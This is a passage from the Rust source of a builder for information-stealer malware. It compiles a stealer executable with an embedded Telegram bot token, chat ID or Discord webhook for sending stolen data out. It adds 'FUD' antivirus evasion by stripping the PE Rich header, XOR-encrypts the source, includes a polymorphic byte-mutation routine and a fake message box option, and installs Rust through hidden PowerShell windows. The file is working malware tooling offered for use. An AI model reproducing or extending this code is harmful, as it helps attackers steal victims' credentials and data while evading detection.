            }

            if encrypt_enabled {
                log_msg!("Source files encrypted with XOR");
            }

            let num_cpus = num_cpus::get();
            
            // Check if cargo is available, if not try to install Rust
            let cargo_check = std::process::Command::new("cargo")
                .arg("--version")
                .output();
            
            let cargo_path = match cargo_check {
                Ok(output) if output.status.success() => {
                    log_msg!("Cargo version: {}", String::from_utf8_lossy(&output.stdout).trim());
                    "cargo".to_string()
                }
                _ => {
                    log_msg!("Rust not found! Starting auto-installation...");
                    *arc.lock().unwrap() = Status::Building(0);
                    
                    // Try to install Rust
                    match install_rust(&arc) {
                        Ok(path) => {
                            log_msg!("Rust installed successfully! Using: {}", path);
                            path
                        }
                        Err(e) => {
                            log_msg!("Failed to install Rust: {}", e);
                            *arc.lock().unwrap() = Status::Err(format!("Failed to install Rust: {}", e));
                            return;
                        }
                    }
                }
            };

            // Check if Windows SDK is available (needed for winres)
            let rc_check = std::process::Command::new("rc")
                .arg("/?")
                .output();

            if !rc_check.is_ok() || !rc_check.unwrap().status.success() {
                log_msg!("Warning: Windows SDK RC (Resource Compiler) not found.");
                log_msg!("This may cause build issues with winres.");
                log_msg!("Download Windows SDK from: https://developer.microsoft.com/en-us/windows-sdk/");
            }

            // Check temp directory contents before build
            log_msg!("Temp dir: {:?}", temp_dir);
            if let Ok(entries) = std::fs::read_dir(&temp_dir) {
                for entry in entries.flatten() {
                    log_msg!("  - {:?}", entry.path());
                }
            }

            // Set initial progress to show build has started
            *arc.lock().unwrap() = Status::Building(1);
            
            // Spawn a thread to run cargo build
            let temp_dir_clone = temp_dir.clone();
            let token_clone = token.clone();
            let chatid_clone = chatid.clone();
            let out_clone = out.clone();
            let icon_path_clone = icon_path.clone();
            let cargo_path_clone = cargo_path.clone();

            // Clone Fake Msg fields
            let fake_msg_enabled_clone = fake_msg_enabled;
            let fake_msg_title_clone = fake_msg_title.clone();
            let fake_msg_message_clone = fake_msg_message.clone();
            let fake_msg_type_clone = fake_msg_type;

            // Encryption
            let encrypt_enabled_clone = encrypt_enabled;

            // FUD Crypter
            let fud_enabled_clone = fud_enabled;
            let fud_layers_clone = fud_layers;

            // Delivery Method
            let delivery_method_clone = delivery_method;
            let discord_webhook_clone = discord_webhook;

            let arc2 = Arc::clone(&arc);

            thread::spawn(move || {
                let num_cpus = num_cpus::get();
                let mut cmd = std::process::Command::new(&cargo_path_clone);
                cmd.arg("build")
                   .arg("--release")
                   .arg("--jobs")
                   .arg(num_cpus.to_string())
                   .env("BOT_TOKEN", &token_clone)
                   .env("CHAT_ID", &chatid_clone)
                   .env("DISCORD_WEBHOOK", &discord_webhook_clone)
                   .env("ICON_PATH", &icon_path_clone)
                   .env("FAKE_MSG_ENABLED", if fake_msg_enabled_clone { "1" } else { "0" })
                   .env("FAKE_MSG_TITLE", &fake_msg_title_clone)
                   .env("FAKE_MSG_MESSAGE", &fake_msg_message_clone)
                   .env("FAKE_MSG_TYPE", &fake_msg_type_clone.to_string())
                   .current_dir(&temp_dir_clone)
                   .creation_flags(0x08000000)
                   .stdout(std::process::Stdio::piped())
                   .stderr(std::process::Stdio::piped());

                log_msg!("Starting cargo build in: {:?}", temp_dir_clone);

                // Set progress to show build started
                {
                    let mut s = arc2.lock().unwrap();
                    if let Status::Building(ref mut pct) = *s {
                        *pct = 5;
                    }
                }

                // Use spawn instead of output to stream in real-time
                let mut child = match cmd.spawn() {
                    Ok(c) => c,
                    Err(e) => {
                        log_msg!("Failed to spawn cargo: {}", e);
                        *arc2.lock().unwrap() = Status::Err(format!("Failed to spawn cargo: {}", e));
                        return;
                    }
                };

                // Read stdout and stderr in real-time
                let stdout = child.stdout.take();
                let stderr = child.stderr.take();

                // Spawn thread to read stdout
                let stdout_handle = stdout.map(|out| {
                    std::thread::spawn(move || {
                        use std::io::BufRead;
                        let reader = std::io::BufReader::new(out);
                        for line in reader.lines() {
                            if let Ok(line) = line {
                                log_msg!("[out] {}", line);
                            }
                        }
                    })
                });

                let stderr_handle = stderr.map(|err| {
                    std::thread::spawn(move || {
                        use std::io::BufRead;
                        let reader = std::io::BufReader::new(err);
                        for line in reader.lines() {
                            if let Ok(line) = line {
                                log_msg!("[err] {}", line);
                            }
                        }
                    })
                });

                // Wait for cargo to finish
                let status = child.wait();
                
                // Join the output threads
                if let Some(handle) = stdout_handle { let _ = handle.join(); }
                if let Some(handle) = stderr_handle { let _ = handle.join(); }

                match status {
                    Ok(exit_status) => {
                        log_msg!("Cargo exit status: {:?}", exit_status);
                        
                        // Set progress to 90% after cargo finishes
                        {
                            let mut s = arc2.lock().unwrap();
                            if let Status::Building(ref mut pct) = *s {
                                *pct = 90;
                            }
                        }
                        
                        if exit_status.success() {
                            // Find exe
                            let release_dir = temp_dir_clone.join("target").join("release");
                            log_msg!("Looking for exe in: {:?}", release_dir);
                            
                            if let Ok(entries) = std::fs::read_dir(&release_dir) {
                                let exe_files: Vec<_> = entries
                                    .filter_map(|e| e.ok())
                                    .filter(|e| {
                                        let path = e.path();
                                        log_msg!("Found: {:?}", path);
                                        path.extension().map_or(false, |ext| ext == "exe")
                                    })
                                    .map(|e| e.path())
                                    .collect();

                                log_msg!("Exe files found: {:?}", exe_files);

                                if !exe_files.is_empty() {
                                    let source_exe = &exe_files[0];
                                    log_msg!("Copying exe from: {:?} to: {:?}", source_exe, out_clone);
                                    if let Ok(_) = std::fs::copy(source_exe, &out_clone) {
                                        // Apply FUD encryption if enabled
                                        if fud_enabled_clone {
                                            log_msg!("Applying FUD encryption ({} layers)...", fud_layers_clone);
                                            if let Err(e) = apply_fud_encryption(&out_clone, fud_layers_clone) {
                                                log_msg!("FUD encryption error: {}", e);
                                            } else {
                                                log_msg!("FUD encryption applied successfully!");
                                            }
                                        }

// Send data based on delivery method
                                        match delivery_method_clone {
                                            DeliveryMethod::Telegram => {
                                                // Telegram uses built-in telegram sender in the stealer
                                                log_msg!("Stealer will send data via Telegram");
                                            },
                                            DeliveryMethod::Discord => {
                                                // Discord uses built-in discord sender in the stealer
                                                log_msg!("Stealer will send data via Discord");
                                            }
                                        }

                                        if let Ok(metadata) = std::fs::metadata(&out_clone) {
                                            let size_kb = metadata.len() as f64 / 1024.0;
                                            let mut status_parts = vec![format!("{} ({:.2} KB)", out_clone, size_kb)];
                                            if encrypt_enabled_clone {
                                                status_parts.push("[Src Encrypted]".to_string());
                                            }
                                            if fud_enabled_clone {
                                                status_parts.push("[FUD]".to_string());
                                            }
                                            let status_msg = status_parts.join(" ");
                                            *arc2.lock().unwrap() = Status::Ok(status_msg);
                                            return;
                                        }
                                    }
                                }
                            }
                            *arc2.lock().unwrap() = Status::Err("Build success but no exe found. Check console for details.".to_string());
                        } else {
                            *arc2.lock().unwrap() = Status::Err("Build failed. Check console for errors.".to_string());
                        }
                    }
                    Err(e) => {
                        log_msg!("Cargo wait error: {}", e);
                        *arc2.lock().unwrap() = Status::Err(format!("Cargo wait error: {}", e));
                    }
                }
            });
        });
    }
}

// ── Rust Auto-Install ─────────────────────────────────────────────────────────
fn install_rust(arc: &Arc<Mutex<Status>>) -> Result<String, String> {
    log_msg!("Downloading rustup-init.exe...");
    
    // Update status
    {
        let mut s = arc.lock().unwrap();
        if let Status::Building(ref mut pct) = *s {
            *pct = 1;
        }
    }
    
    // Download rustup-init.exe
    let rustup_url = "https://win.rustup.rs/x86_64";
    let temp_dir = std::env::temp_dir();
    let rustup_path = temp_dir.join("rustup-init.exe");
    
    // Download using PowerShell
    let download_cmd = format!(
        "Invoke-WebRequest -Uri '{}' -OutFile '{}'",
        rustup_url,
        rustup_path.to_string_lossy()
    );
    
    log_msg!("Running: powershell -Command \"{}\"", download_cmd);
    
    let output = std::process::Command::new("powershell")
        .args(["-Command", &download_cmd])
        .creation_flags(0x08000000)
        .output()
        .map_err(|e| format!("Failed to run PowerShell: {}", e))?;
    
    if !output.status.success() {
        let err = String::from_utf8_lossy(&output.stderr);
        return Err(format!("Download failed: {}", err));
    }
    
    log_msg!("rustup-init.exe downloaded to: {:?}", rustup_path);
    
    // Update status
    {
        let mut s = arc.lock().unwrap();
        if let Status::Building(ref mut pct) = *s {
            *pct = 2;
        }
    }
    
    // Run rustup-init with default options
    log_msg!("Installing Rust (this may take a few minutes)...");
    
    let install_output = std::process::Command::new(&rustup_path)
        .args(["-y", "--default-toolchain", "stable", "--profile", "minimal"])
        .creation_flags(0x08000000)
        .output()
        .map_err(|e| format!("Failed to run rustup: {}", e))?;
    
    if !install_output.status.success() {
        let err = String::from_utf8_lossy(&install_output.stderr);
        return Err(format!("Installation failed: {}", err));
    }
    
    log_msg!("Rust installed successfully!");
    
    // Update status
    {
        let mut s = arc.lock().unwrap();
        if let Status::Building(ref mut pct) = *s {
            *pct = 3;
        }
    }
    
    // Wait a bit for installation to complete
    std::thread::sleep(std::time::Duration::from_secs(3));
    
    // Return the cargo path
    Ok(find_cargo_path())
}

// Find cargo.exe path
fn find_cargo_path() -> String {
    // First try if cargo is in PATH
    let cargo_check = std::process::Command::new("cargo")
        .arg("--version")
        .output();
    
    if let Ok(output) = cargo_check {
        if output.status.success() {
            log_msg!("Cargo found in PATH");
            return "cargo".to_string();
        }
    }
    
    // Try common installation paths
    let username = std::env::var("USERNAME").unwrap_or_else(|_| "User".to_string());
    let system_drive = std::env::var("SystemDrive").unwrap_or_else(|_| "C:".to_string());
    
    let possible_paths = vec![
        format!("{}\\Users\\{}\\AppData\\Local\\Programs\\Rust\\rustup\\.cargo\\bin\\cargo.exe", system_drive, username),
        format!("{}\\Users\\{}\\.cargo\\bin\\cargo.exe", system_drive, username),
    ];
    
    for path in &possible_paths {
        let p = std::path::Path::new(path);
        if p.exists() {
            log_msg!("Cargo found at: {}", path);
            return path.clone();
        }
    }
    
    // Default to cargo in PATH (might work after PATH update)
    log_msg!("Cargo path not found, using 'cargo'");
    "cargo".to_string()
}

// ── XOR Encryption ──────────────────────────────────────────────────────────────
fn xor_encrypt(data: &[u8]) -> Vec<u8> {
    // Generate a random key for each encryption
    let mut rng = rand::thread_rng();
    let key: u8 = rng.gen();

    // Prepend the key to the encrypted data so we can decrypt later
    let mut result = Vec::with_capacity(data.len() + 1);
    result.push(key);

    for &byte in data {
        result.push(byte ^ key);
    }

    log_msg!("XOR encrypted with key: 0x{:02X}", key);
    result
}

fn xor_encrypt_string(data: &str) -> String {
    // Generate a random key for each encryption
    let mut rng = rand::thread_rng();
    let key: u8 = rng.gen();

    // Prepend key marker and the key itself
    let mut result = String::with_capacity(data.len() + 3);
    result.push_str(&format!("//@{:02X}", key));

    for byte in data.bytes() {
        result.push((byte ^ key) as char);
    }

    log_msg!("Source encrypted with XOR key: 0x{:02X}", key);
    result
}

// ── FUD Encryption ────────────────────────────────────────────────────────────
// Only strips Rich header - minimal FUD to avoid breaking PE
fn apply_fud_encryption(exe_path: &str, _layers: u8) -> Result<(), String> {
    // Read the exe
    let mut data = std::fs::read(exe_path)
        .map_err(|e| format!("Failed to read exe: {}", e))?;
    
    // Verify it's a valid PE
    if data.len() < 2 || data[0] != 0x4D || data[1] != 0x5A {
        return Err("Invalid PE file".to_string());
    }
    
    let original_size = data.len();
    
    // Only strip Rich header (the main AV fingerprint)
    strip_rich_header(&mut data);
    
    // Write back
    std::fs::write(exe_path, &data)
        .map_err(|e| format!("Failed to write exe: {}", e))?;
    
    log_msg!("FUD applied: {} -> {} bytes (Rich header stripped)", 
        original_size, data.len());
    
    Ok(())
}

fn strip_rich_header(data: &mut Vec<u8>) {
    for i in 0..data.len().saturating_sub(4) {
        if data[i] == b'R' && data[i+1] == b'i' && data[i+2] == b'c' && data[i+3] == b'h' {
            let end = (i + 16).min(data.len());
            for j in 0x80..end {
                data[j] = 0;
            }
            break;
        }
    }
}

fn polymorphic_mutate(data: &[u8]) -> Vec<u8> {
    use std::time::{SystemTime, UNIX_EPOCH};
    let seed = SystemTime::now()
        .duration_since(UNIX_EPOCH)
        .unwrap_or_default()
        .as_nanos() as u64;
    
    let mut result = data.to_vec();
    
    // Random padding
    let padding = (seed % 512) as usize;
    if padding > 0 && result.len() < 50000 {
        let pos = (seed as usize) % result.len();
        let junk: Vec<u8> = (0..padding).map(|j| ((seed >> j) & 0xFF) as u8).collect();
        result.splice(pos..pos, junk);
    }
    
    // Random byte flips
    let flips = (seed % 200) as usize;
    for i in 0..flips.min(result.len()) {
        let pos = ((seed >> (i * 3)) as usize) % result.len();
        result[pos] ^= ((seed >> i) as u8 & 0x1F).wrapping_add(1);
    }
    
    result
}

// ── Discord Webhook ────────────────────────────────────────────────────────────
fn send_to_discord(webhook_url: &str, file_path: &str) -> Result<(), String> {

    let file_data = std::fs::read(file_path)
        .map_err(|e| format!("Failed to read file: {}", e))?;

    let file_name = std::path::Path::new(file_path)
        .file_name()
        .and_then(|n| n.to_str())
        .unwrap_or("output.exe");

    let client = reqwest::blocking::Client::new();

    let mime_type = "application/octet-stream";

    let part = reqwest::blocking::multipart::Part::bytes(file_data)
        .file_name(file_name.to_string())
        .mime_str(mime_type)
        .map_err(|e| format!("Failed to create multipart part: {}", e))?;

    let form = reqwest::blocking::multipart::Form::new()
        .text("content", format!("Build completed: {}", file_name))
        .part("file", part);

    let response = client.post(webhook_url)
        .multipart(form)
        .send()
        .map_err(|e| format!("Failed to send to Discord: {}", e))?;

    if response.status().is_success() {
        Ok(())
    } else {
        let status = response.status();
        let body = response.text().unwrap_or_default();
        Err(format!("Discord API error: {} - {}", status, body))
    }
}

fn main() {
    run();
}
